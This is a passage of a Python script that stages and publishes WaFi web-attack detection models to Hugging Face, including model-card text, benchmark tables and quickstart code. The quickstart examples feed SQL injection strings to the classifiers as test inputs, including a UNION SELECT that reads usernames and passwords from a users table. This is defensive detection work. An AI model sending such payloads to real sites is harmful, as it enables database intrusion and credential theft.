    probs = torch.softmax(model(**batch).logits / {summary.get('temperature')}, dim=-1)[:, 1].tolist()
```
"""
    (out_dir / "README.md").write_text(readme.strip() + "\n", encoding="utf-8")
    return wafi_cfg


def build_root_readme(
    t_cfg: dict[str, Any],
    c_cfg: dict[str, Any],
    s_cfg: dict[str, Any],
    sd_cfg: dict[str, Any],
    dx_cfg: dict[str, Any],
    db_cfg: dict[str, Any],
    pt_cfg: dict[str, Any],
    pc_cfg: dict[str, Any],
    v6_cfg: dict[str, Any],
    v3_cfg: dict[str, Any],
) -> str:
    return f"""---
license: other
license_name: see-model-card
license_link: https://huggingface.co/huangyingting/wafi-models#license-and-provenance
datasets:
  - huangyingting/wafi-datasets
library_name: safetensors
pipeline_tag: text-classification
tags:
  - cybersecurity
  - waf
  - web-security
  - intrusion-detection
  - sql-injection
  - xss
  - deberta-v3
  - pytorch
---

# WaFi WAF Attack Detection Models

Public SafeTensors checkpoints for [WaFi](https://github.com/huangyingting/wafi-models), evaluating HTTP request field values across **13 attack classes** (`sql`, `lookup`, `path`, `xss`, `shell`, `template`, `nosql`, `ssrf`, `xml`, `deser`, `ldap`, `xpath`, `code`) plus a primary binary attack score.

Every folder in this repository maps **1-to-1 to a training script** in [`github.com/huangyingting/wafi-models`](https://github.com/huangyingting/wafi-models), containing only the representative best checkpoint from each script (no failed intermediate ablations or `.resume.pt` files). Full training code, ablations, and bilingual retrospectives live in [`huangyingting/wafi-models`](https://github.com/huangyingting/wafi-models), and the dataset pipeline lives in [`huangyingting/wafi-datasets`](https://huggingface.co/datasets/huangyingting/wafi-datasets).

## Script-to-Model Directory (`1-to-1` Mapping)

### Main Experiment Paths (`20261231_v3.4`, `experiments/`)

| HF Folder | Training Script | Former ID | Params | Primary File | Role |
| --- | --- | --- | ---: | ---: | --- |
| [`train-transformer/`](train-transformer/) | [`experiments/transformer/train_transformer.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/transformer/train_transformer.py) | `k2_splicehard` | 2.27M | `model.safetensors` (8.67 MiB × 3 seeds) | **Overall winner** — best standalone recall & padding resilience |
| [`train-cnn/`](train-cnn/) | [`experiments/cnn/train_cnn.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/cnn/train_cnn.py) | `u1_k2data` | 2.34M | `model.safetensors` (8.92 MiB × 3 seeds) | 3-layer dilated 1D CNN champion |
| [`train-student/`](train-student/) | [`experiments/student/train_student.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/student/train_student.py) | `t2_pad3` | 4.21M | `model.safetensors` (16.06 MiB × 3 seeds) | **Fastest CPU** (~3× lower latency: 0.86 ms P50) |
| [`train-student-distill/`](train-student-distill/) | [`experiments/distillation/train_student_distill.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/distillation/train_student_distill.py) | `b1_mixed` | 4.21M | `model.safetensors` (16.06 MiB, seed1) | Best distilled Student on selection half (see confirmation caveat) |
| [`train-deberta-teacher-xsmall/`](train-deberta-teacher-xsmall/) | [`experiments/distillation/train_deberta_teacher.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/distillation/train_deberta_teacher.py) | `deberta_pad` | 70.84M | HF `model.safetensors` ({dx_cfg['weights_mib']['model.safetensors']:.2f} MiB) + tokenizer | **Offline teacher (xsmall)** — HF `transformers`-native, best ensemble partner (`95.63`) |
| [`train-deberta-teacher-base/`](train-deberta-teacher-base/) | [`experiments/distillation/train_deberta_teacher.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/distillation/train_deberta_teacher.py) | `deberta_base` | 184.43M | HF `model.safetensors` ({db_cfg['weights_mib']['model.safetensors']:.2f} MiB) + tokenizer | **Offline teacher (base)** — HF `transformers`-native, highest single-model recall |
| [`pretrain-transformer-benign/`](pretrain-transformer-benign/) | [`experiments/transformer/pretrain_transformer_benign.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/transformer/pretrain_transformer_benign.py) | `mix.pt` | 2.24M | `model.safetensors` ({pt_cfg['weights_mib']:.2f} MiB) | Masked-byte benign pretrained encoder (`init="mix"` for `train-transformer`) |
| [`pretrain-cnn-benign/`](pretrain-cnn-benign/) | [`experiments/cnn/pretrain_cnn_benign.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/cnn/pretrain_cnn_benign.py) | `p2.pt` | 2.30M | `model.safetensors` ({pc_cfg['weights_mib']:.2f} MiB) | Masked-byte benign pretrained encoder for `train-cnn` |

### Legacy `wafi-ml` Production Pipeline (`src/wafi_models/waf_attack/`)

| HF Folder | Training Script | Former ID | Params | Primary Files | Role |
| --- | --- | --- | ---: | --- | --- |
| [`student-ngram-mlp-v6/`](student-ngram-mlp-v6/) | [`src/wafi_models/waf_attack/student_ngram_mlp.py`](https://github.com/huangyingting/wafi-models/blob/main/src/wafi_models/waf_attack/student_ngram_mlp.py) | `wafi-attack-student-v6` | 4.21M | `seed{{1,2,3}}/student_model{{,_int8}}.safetensors` (8.03 / 4.16 MiB) | Legacy `v6` Student (`v3.2` data, includes INT8 quantized weights) |
| [`teacher-deberta-v3/`](teacher-deberta-v3/) | [`src/wafi_models/waf_attack/teacher_deberta.py`](https://github.com/huangyingting/wafi-models/blob/main/src/wafi_models/waf_attack/teacher_deberta.py) | `wafi-attack-teacher-v3` | 70.83M | HF `model.safetensors` ({v3_cfg['weights_mib']:.2f} MiB) + tokenizer | Legacy `v3` DeBERTa-v3-xsmall Teacher (`v2.1`, temperature-calibrated) |

Every file's SHA-256 checksum is recorded in [`SHA256SUMS.txt`](SHA256SUMS.txt), and every model folder includes exact `training_script` and `training_command` metadata in its `config.json` / `wafi_config.json`.

## Benchmark Summary (`20261231_v3.4`)

### Online-candidate families (3-seed averages)

| Metric | `train-student` | `train-cnn` | **`train-transformer`** |
| --- | ---: | ---: | ---: |
| Selection half, capped score (cap 10) | 92.00 | 93.81 | **94.23** |
| **Untouched confirmation half, capped score (cap 10)** | 87.31 | 86.79 | **91.84** |
| Confirmation half, 13-class macro recall (`0.1%` / `0.5%` FPR) | 90.3% / 96.3% | 88.9% / 98.0% | **95.9% / 98.5%** |
| 18 unseen attack sources, 13-class macro recall (`0.1%` / `0.5%` FPR) | 82.7% / 88.0% | 86.1% / 88.8% | **87.5% / 91.5%** |
| Unseen sources, long-attack (>512 B) miss rate (`0.5%` FPR) | 49.9% | 36.0% | **30.8%** |
| Short attacks hidden inside 1–8 KiB padding, worst of 6 types (`0.5%` FPR) | 76.5% | 91.4% | **95.0%** |
| Long-field benign FPR, selection / confirmation (`0.5%` FPR) | **0.041% / 0.067%** | 0.082% / 0.101% | 0.082% / 0.107% |
| Selection threshold applied to confirmation half, actual FPR (`0.1%` / `0.5%`) | 0.46% / 0.63% | 0.23% / 0.70% | **0.21% / 0.45%** |
| Single-thread PyTorch CPU latency, P50 / P95 / P99 (ms/request) | **0.86 / 3.45 / 6.63** | 2.77 / 12.12 / 23.43 | 2.87 / 11.89 / 25.82 |

*Distillation note:* `train-student-distill` (`b1_mixed`, 1 seed) reached **92.83** on the selection half (above `train-student`'s 92.00) but dropped to **82.53** on the untouched confirmation half (vs. `train-student`'s 88.17 on seed 1); see [`docs/07-distillation-and-teacher.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/07-distillation-and-teacher.md).

### Offline DeBERTa teachers (1 seed, selection half + unseen group 1, cap 10)

| Model | Select `0.1%` | Group 1 `0.1%` | Select `0.5%` | Group 1 `0.5%` | Mean | Long-field FPR (`0.5%`) |
| --- | ---: | ---: | ---: | ---: | ---: | ---: |
| `train-transformer` (3-seed mean) | 96.77% | 84.78% | 98.48% | 89.46% | 92.37 | 0.25% |
| `train-deberta-teacher-xsmall` (1 seed) | 98.14% | 83.87% | 99.33% | 92.80% | 93.53 | 0.46% |
| **`train-deberta-teacher-base`** (1 seed) | **98.87%** | **85.47%** | **99.62%** | **93.06%** | **94.26** | 1.03% |
| **`train-transformer` + `deberta-teacher-xsmall` ensemble** | **99.1%** | **89.0%** | **99.6%** | **94.9%** | **95.63** | **0.14%** |

## Quickstart

### 1. Any DeBERTa Teacher (`train-deberta-teacher-xsmall`, `train-deberta-teacher-base`, `teacher-deberta-v3`)

```python
import torch
from transformers import AutoModelForSequenceClassification, AutoTokenizer

repo = "huangyingting/wafi-models"
sub = "train-deberta-teacher-xsmall"  # or "train-deberta-teacher-base" / "teacher-deberta-v3"

tok = AutoTokenizer.from_pretrained(repo, subfolder=sub)
model = AutoModelForSequenceClassification.from_pretrained(repo, subfolder=sub).eval()

batch = tok(["page=2&sort=asc", "' UNION SELECT 1,2-- "], padding=True, truncation=True, max_length=512, return_tensors="pt")
with torch.inference_mode():
    logits = model(**batch).logits
    attack_scores = (logits[:, 1] - logits[:, 0]).tolist()
```

### 2. Byte-level Transformer, CNN, and Student (`train-transformer`, `train-cnn`, `train-student`, `train-student-distill`)

```python
import json, sys, numpy as np, torch
from huggingface_hub import hf_hub_download
from safetensors.torch import load_file

# Clone https://github.com/huangyingting/wafi-models and add experiments/transformer to sys.path
sys.path.insert(0, "wafi-models/experiments/transformer")
from transformer_model import TransformerRecipe

cfg_path = hf_hub_download("huangyingting/wafi-models", "train-transformer/config.json")
weights_path = hf_hub_download("huangyingting/wafi-models", "train-transformer/model.safetensors")

cfg = json.loads(open(cfg_path).read())
recipe = TransformerRecipe(**dict(cfg["recipe"], init=""))
model = recipe.model().eval()
model.load_state_dict(load_file(weights_path), strict=True)

samples = [b"page=2&sort=asc", b"' UNION SELECT username,password FROM users-- "]
table = recipe.table(
    np.frombuffer(b"".join(samples), dtype=np.uint8),
    np.array([len(s) for s in samples], dtype=np.int64),
    np.zeros(len(samples), dtype=np.int64),
)
with torch.inference_mode():
    attack_logits = table.forward(model.to(table.start.device), np.arange(len(samples)), drop=0.0)[:, 0].cpu().tolist()
```

## Thresholds & Deployment Guidance

- **Start in detect / log-only mode** and recalibrate thresholds on your own benign traffic before blocking (FPR shifts across sites).
- **Primary seed thresholds (selection half, uncapped request FPR):**
  - `train-transformer` (`seed1`): `0.1%` = `{t_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` = `{t_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `train-cnn` (`seed1`): `0.1%` = `{c_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` = `{c_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `train-student` (`seed1`): `0.1%` = `{s_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` = `{s_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `train-student-distill` (`seed1`): `0.1%` = `{sd_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` = `{sd_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `train-deberta-teacher-xsmall` (`seed1`): `0.1%` = `{dx_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` = `{dx_cfg['thresholds']['uncapped']['fpr_0.5pct']}`
  - `train-deberta-teacher-base` (`seed1`): `0.1%` = `{db_cfg['thresholds']['uncapped']['fpr_0.1pct']}`, `0.5%` = `{db_cfg['thresholds']['uncapped']['fpr_0.5pct']}`

## License and Provenance

- **Training code & docs:** [`huangyingting/wafi-models`](https://github.com/huangyingting/wafi-models)
- **Dataset:** [`huangyingting/wafi-datasets`](https://huggingface.co/datasets/huangyingting/wafi-datasets); upstream licenses in [`wafi-datasets/LICENSES.md`](https://github.com/huangyingting/wafi-datasets/blob/main/LICENSES.md).
- **DeBERTa base models:** [`microsoft/deberta-v3-xsmall`](https://huggingface.co/microsoft/deberta-v3-xsmall) and [`microsoft/deberta-v3-base`](https://huggingface.co/microsoft/deberta-v3-base) (MIT License).
"""


def write_sha256sums(release_dir: Path) -> None:
    lines: list[str] = []
    for p in sorted(release_dir.rglob("*")):
        if p.is_file() and p.name != "SHA256SUMS.txt":
            lines.append(f"{sha256_file(p)}  {p.relative_to(release_dir).as_posix()}")
    (release_dir / "SHA256SUMS.txt").write_text("\n".join(lines) + "\n", encoding="utf-8")


def main() -> int:
    parser = argparse.ArgumentParser(description="Build and publish all 10 script-aligned WaFi models to Hugging Face.")
    parser.add_argument(
        "--out-dir",
        type=Path,
        default=REPO_ROOT / "checkpoints/hf-release",
        help="Target staging directory (default: checkpoints/hf-release)",
    )
    parser.add_argument("--publish", action="store_true", help="Upload staged release to Hugging Face Hub")
    parser.add_argument("--repo-id", default="huangyingting/wafi-models", help="Hugging Face model repo ID")
    parser.add_argument("--public", action="store_true", help="Make the Hugging Face repo public")
    parser.add_argument(
        "--message",
        default="release: publish 10 script-aligned WaFi WAF attack models (experiments + legacy wafi-ml)",
    )
    args = parser.parse_args()

    out_dir = args.out_dir.resolve()
    if out_dir.exists():
        shutil.rmtree(out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)

    data_meta = json.loads((SHARED_DATA / "data.json").read_text("utf-8"))
    final_report = json.loads((REPO_ROOT / "reports/waf_attack_final_v1.json").read_text("utf-8"))
    every_run = json.loads((REPO_ROOT / "reports/waf_attack_every_run_v1.json").read_text("utf-8"))
    ref_sel = Referee(confirm=False)
    ref_cnf = Referee(confirm=True)

    print("[1/10] train-transformer (experiments/transformer/train_transformer.py -> k2_splicehard)...", flush=True)
    t_recipe = json.loads((REPO_ROOT / "experiments/transformer/champion.json").read_text("utf-8"))["recipe"]
    t_cfg = export_small_family(
        release_dir=out_dir,
        folder_name="train-transformer",
        training_script="experiments/transformer/train_transformer.py",
        training_command="uv run --no-sync python experiments/transformer/train_transformer.py",
        former_name="k2_splicehard",
        family="byte_ngram_transformer",
        src_run_dir=WORK / "transformer/runs/k2_splicehard",
        recipe_dict=t_recipe,
        recipe_cls=TransformerRecipe,
        seeds=[1, 2, 3],
        final_report=final_report,
        final_key="k2_splicehard",
        cpu_key="k2_splicehard",
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
        summary_blurb="Overall champion: byte 2-5-gram patch encoder + 1D convolution layer + 4-head RoPE attention layer.",
        readme_body="""# `train-transformer`

Overall winner across all WaFi WAF attack model families, trained by [`experiments/transformer/train_transformer.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/transformer/train_transformer.py) (former experiment ID: **`k2_splicehard`**).

- **Architecture:** 65,536×32 hashed byte 2–5-gram patch table (8-byte patches, 512-byte windows / 256 overlap, shape folding) + Layer 1 dilated Conv1D + Layer 2 4-head RoPE self-attention + bag-of-ngrams skip head (2.27M parameters, 8.67 MiB FP32). Initialized from `pretrain-transformer-benign` (`mix.pt`).
- **Untouched confirmation half (3-seed mean):** **91.84** capped score · **95.9% / 98.5%** 13-class macro recall (`0.1%` / `0.5%` FPR) · **0.21% / 0.45%** actual FPR at selection thresholds.
- **Unseen sources (18 held-out sources):** **87.5% / 91.5%** macro recall · **30.8%** long-attack (>512 B) miss rate.
- **Padding resilience:** **95.0%** worst-case recall across 6 padding styles (1–8 KiB).
- **Single-thread PyTorch CPU latency:** P50 **2.87 ms**, P95 **11.89 ms**, P99 **25.82 ms**.

See [`docs/06-transformer-path.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/06-transformer-path.md).
""",
    )

    print("[2/10] train-cnn (experiments/cnn/train_cnn.py -> u1_k2data)...", flush=True)
    c_recipe = json.loads((REPO_ROOT / "experiments/cnn/champion.json").read_text("utf-8"))["recipe"]
    c_cfg = export_small_family(
        release_dir=out_dir,
        folder_name="train-cnn",
        training_script="experiments/cnn/train_cnn.py",
        training_command="uv run --no-sync python experiments/cnn/train_cnn.py",
        former_name="u1_k2data",
        family="byte_ngram_cnn",
        src_run_dir=WORK / "cnn/runs/u1_k2data",
        recipe_dict=c_recipe,
        recipe_cls=CnnRecipe,
        seeds=[1, 2, 3],
        final_report=final_report,
        final_key="cnn:u1_k2data",
        cpu_key="u1_k2data",
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
        summary_blurb="Byte 2-5-gram patch encoder + 3-layer dilated 1D CNN with pooled, local-patch, and bag-of-ngrams heads.",
        readme_body="""# `train-cnn`

Champion of WaFi's byte-level 1D CNN path, trained by [`experiments/cnn/train_cnn.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/cnn/train_cnn.py) (former experiment ID: **`u1_k2data`**).

- **Architecture:** 65,536×32 hashed byte 2–5-gram patch table (8-byte patches, 512-byte windows / 256 overlap, shape folding) + 3 dilated Conv1D residual blocks (dilations 1, 2, 4) + pooled, local-patch, and bag-of-ngrams heads (2.34M parameters, 8.92 MiB FP32).
- **Untouched confirmation half (3-seed mean):** **86.79** capped score · **88.9% / 98.0%** 13-class macro recall (`0.1%` / `0.5%` FPR).
- **Unseen sources (18 held-out sources):** **86.1% / 88.8%** macro recall · **36.0%** long-attack (>512 B) miss rate.
- **Padding resilience:** **91.4%** worst-case recall across 6 padding styles (1–8 KiB).
- **Single-thread PyTorch CPU latency:** P50 **2.77 ms**, P95 **12.12 ms**, P99 **23.43 ms**.

See [`docs/05-cnn-path.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/05-cnn-path.md).
""",
    )

    print("[3/10] train-student (experiments/student/train_student.py -> t2_pad3)...", flush=True)
    s_recipe = json.loads((REPO_ROOT / "experiments/student/champion.json").read_text("utf-8"))["recipe"]
    s_cfg = export_small_family(
        release_dir=out_dir,
        folder_name="train-student",
        training_script="experiments/student/train_student.py",
        training_command="uv run --no-sync python experiments/student/train_student.py",
        former_name="t2_pad3",
        family="hashed_ngram_mlp_student",
        src_run_dir=WORK / "student/runs/t2_pad3",
        recipe_dict=s_recipe,
        recipe_cls=Recipe,
        seeds=[1, 2, 3],
        final_report=final_report,
        final_key="student:t2_pad3",
        cpu_key="t2_pad3",
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
        summary_blurb="Fastest CPU candidate: hashed byte 2-5-gram EmbeddingBag (sum+max) + 96-d SiLU MLP with linear skip.",
        readme_body="""# `train-student`

Fastest CPU champion across WaFi's WAF attack models (~3× lower latency than CNN/Transformer), trained by [`experiments/student/train_student.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/student/train_student.py) (former experiment ID: **`t2_pad3`**).

- **Architecture:** 65,536×64 hashed byte 2–5-gram EmbeddingBag (sum/√N + max pooling over 512-byte windows / 256 overlap) + 96-hidden SiLU MLP + linear skip connection (4.21M parameters, 16.06 MiB FP32).
- **Untouched confirmation half (3-seed mean):** **87.31** capped score · **90.3% / 96.3%** 13-class macro recall (`0.1%` / `0.5%` FPR).
- **Unseen sources (18 held-out sources):** **82.7% / 88.0%** macro recall · **49.9%** long-attack (>512 B) miss rate.
- **Padding resilience:** **76.5%** worst-case recall across 6 padding styles (1–8 KiB).
- **Single-thread PyTorch CPU latency:** P50 **0.86 ms**, P95 **3.45 ms**, P99 **6.63 ms** (lowest long-field benign FPR: 0.041% / 0.067%).

See [`docs/04-student-path.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/04-student-path.md).
""",
    )

    print("[4/10] train-student-distill (experiments/distillation/train_student_distill.py -> b1_mixed)...", flush=True)
    b1_dir = WORK / "distill/runs/b1_mixed"
    b1_recipe = json.loads(load_safetensors_meta(b1_dir / "seed1.safetensors")["recipe"])
    sd_cfg = export_small_family(
        release_dir=out_dir,
        folder_name="train-student-distill",
        training_script="experiments/distillation/train_student_distill.py",
        training_command="uv run --no-sync python experiments/distillation/train_student_distill.py",
        former_name="b1_mixed",
        family="distilled_hashed_ngram_mlp_student",
        src_run_dir=b1_dir,
        recipe_dict=b1_recipe,
        recipe_cls=DistillRecipe,
        seeds=[1],
        final_report=None,
        final_key=None,
        cpu_key=None,
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
        summary_blurb="Best selection-half distilled Student (k2+j2 teacher scores on unlabeled mixtures); kept for reproducibility.",
        readme_body="""# `train-student-distill`

Best selection-half checkpoint from [`experiments/distillation/train_student_distill.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/distillation/train_student_distill.py) (former experiment ID: **`b1_mixed`**, seed 1).

- **Architecture:** Identical to `train-student` (65,536×64 hashed byte 2–5-gram EmbeddingBag + 96-d SiLU MLP, 4.21M parameters, 16.06 MiB FP32), trained with teacher soft targets from `k2_splicehard + j2_shape_slide` over 1.2M unlabeled mixtures (`mixed.npz`).
- **Selection half (seed 1):** **92.83** capped score (`91.63` uncapped) — outperformed `train-student` (`92.00`).
- **Untouched confirmation half (seed 1):** **82.53** capped score (vs. `train-student`'s **88.17** on seed 1) — distillation overfit to the selection-half teacher distribution and was **not** promoted over `train-student` / `train-transformer`. Published here for full transparency and reproducibility.

See [`docs/07-distillation-and-teacher.md`](https://github.com/huangyingting/wafi-models/blob/main/docs/07-distillation-and-teacher.md).
""",
    )

    print("[5/10] train-deberta-teacher-xsmall (experiments/distillation/train_deberta_teacher.py -> deberta_pad)...", flush=True)
    dx_cfg = export_deberta_teacher(
        release_dir=out_dir,
        folder_name="train-deberta-teacher-xsmall",
        former_name="deberta_pad",
        base_model="microsoft/deberta-v3-xsmall",
        src_st=WORK / "distill/teachers/deberta_pad/seed1.safetensors",
        partial_npz=WORK / "distill/deberta_partial.npz",
        every_run_key="deberta-v3-xsmall",
        training_command="uv run --no-sync python experiments/distillation/train_deberta_teacher.py --model microsoft/deberta-v3-xsmall",
        extra_notes="- **Best ensemble partner:** Ensembling with `train-transformer` achieves **95.63** partial cap-10 mean (95% CI gain over standalone xsmall: `[+1.01, +3.27]`) and drops long-field benign FPR to **0.14%**.",
        every_run=every_run,
        final_report=final_report,
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
    )

    print("[6/10] train-deberta-teacher-base (experiments/distillation/train_deberta_teacher.py -> deberta_base)...", flush=True)
    db_cfg = export_deberta_teacher(
        release_dir=out_dir,
        folder_name="train-deberta-teacher-base",
        former_name="deberta_base",
        base_model="microsoft/deberta-v3-base",
        src_st=WORK / "distill/teachers/deberta_base/seed1.safetensors",
        partial_npz=WORK / "distill/deberta_base_partial.npz",
        every_run_key="deberta-v3-base",
        training_command="uv run --no-sync python experiments/distillation/train_deberta_teacher.py --model microsoft/deberta-v3-base",
        extra_notes="- **Highest single-model recall:** Outperforms `xsmall` on selection and group-1 unseen recall (`94.26` vs `93.53` mean), with higher long-field benign FPR (`1.03%` vs `0.46%`) and 2.6× parameter count.",
        every_run=every_run,
        final_report=final_report,
        data_meta=data_meta,
        ref_sel=ref_sel,
        ref_cnf=ref_cnf,
    )

    print("[7/10] pretrain-transformer-benign (experiments/transformer/pretrain_transformer_benign.py -> mix.pt)...", flush=True)
    pt_cfg = export_pretrained_encoder(
        release_dir=out_dir,
        folder_name="pretrain-transformer-benign",
        training_script="experiments/transformer/pretrain_transformer_benign.py",
        training_command="uv run --no-sync python experiments/transformer/pretrain_transformer_benign.py",
        former_name="mix.pt",
        src_pt=WORK / "transformer/pretrained/mix.pt",
        src_json=WORK / "transformer/pretrained/mix.json",
        data_meta=data_meta,
        summary_blurb="Self-supervised masked-byte benign pretrained encoder (12,000 steps) used as init='mix' for train-transformer.",
        readme_body="""# `pretrain-transformer-benign`

Self-supervised masked-byte benign pretrained encoder trained by [`experiments/transformer/pretrain_transformer_benign.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/transformer/pretrain_transformer_benign.py) (former local file: **`mix.pt`**, converted losslessly to `model.safetensors`).

- **Role:** Exact initialization checkpoint (`init="mix"`) used to start supervised training of [`train-transformer`](../train-transformer/) (`k2_splicehard`).
- **Parameters:** 2.24M (25 tensors, FP32, encoder weights only — classification heads are initialized fresh during supervised fine-tuning).
- **Training:** 12,000 steps × 1,024 rows/step on benign HTTP field values (`all` benign, 600k/epoch, shape folding enabled).
""",
    )

    print("[8/10] pretrain-cnn-benign (experiments/cnn/pretrain_cnn_benign.py -> p2.pt)...", flush=True)
    pc_cfg = export_pretrained_encoder(
        release_dir=out_dir,
        folder_name="pretrain-cnn-benign",
        training_script="experiments/cnn/pretrain_cnn_benign.py",
        training_command="uv run --no-sync python experiments/cnn/pretrain_cnn_benign.py",
        former_name="p2.pt",
        src_pt=WORK / "cnn/pretrained/p2.pt",
        src_json=WORK / "cnn/pretrained/p2.json",
        data_meta=data_meta,
        summary_blurb="Self-supervised masked-byte benign pretrained 3-layer dilated CNN encoder (12,000 steps).",
        readme_body="""# `pretrain-cnn-benign`

Self-supervised masked-byte benign pretrained 1D CNN encoder trained by [`experiments/cnn/pretrain_cnn_benign.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/cnn/pretrain_cnn_benign.py) (former local file: **`p2.pt`**, converted losslessly to `model.safetensors`).

- **Role:** Benign-only masked-patch pretrained backbone for the 3-layer dilated CNN path (`experiments/cnn/`).
- **Parameters:** 2.30M (33 tensors, FP32, encoder weights only).
- **Training:** 12,000 steps × 1,024 rows/step on benign HTTP field values (`all` benign, 600k/epoch, shape folding enabled).
""",
    )

    print("[9/10] student-ngram-mlp-v6 (src/wafi_models/waf_attack/student_ngram_mlp.py -> v6)...", flush=True)
    v6_cfg = export_legacy_student_v6(release_dir=out_dir)

    print("[10/10] teacher-deberta-v3 (src/wafi_models/waf_attack/teacher_deberta.py -> v3)...", flush=True)
    v3_cfg = export_legacy_teacher_v3(release_dir=out_dir)

    (out_dir / "README.md").write_text(
        build_root_readme(t_cfg, c_cfg, s_cfg, sd_cfg, dx_cfg, db_cfg, pt_cfg, pc_cfg, v6_cfg, v3_cfg).strip() + "\n",
        encoding="utf-8",
    )
    write_sha256sums(out_dir)

    total_mib = sum(p.stat().st_size for p in out_dir.rglob("*") if p.is_file()) / (1 << 20)
    file_count = sum(1 for p in out_dir.rglob("*") if p.is_file())
    print(f"\nAll 10 script-aligned models exported & verified in {out_dir} ({file_count} files, {total_mib:.2f} MiB)")
    for p in sorted(out_dir.rglob("*")):
        if p.is_file():
            print(f"  {p.relative_to(out_dir).as_posix():58s} {p.stat().st_size / (1 << 20):7.2f} MiB")

    if args.publish:
        from huggingface_hub import HfApi

        api = HfApi()
        api.create_repo(repo_id=args.repo_id, repo_type="model", private=not args.public, exist_ok=True)
        api.upload_folder(
            folder_path=str(out_dir),
            repo_id=args.repo_id,
            repo_type="model",
            commit_message=args.message,
            delete_patterns="*",
        )
        info = api.model_info(args.repo_id)
        print(f"\nPublished to https://huggingface.co/{args.repo_id} (private={info.private}, sha={info.sha})")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
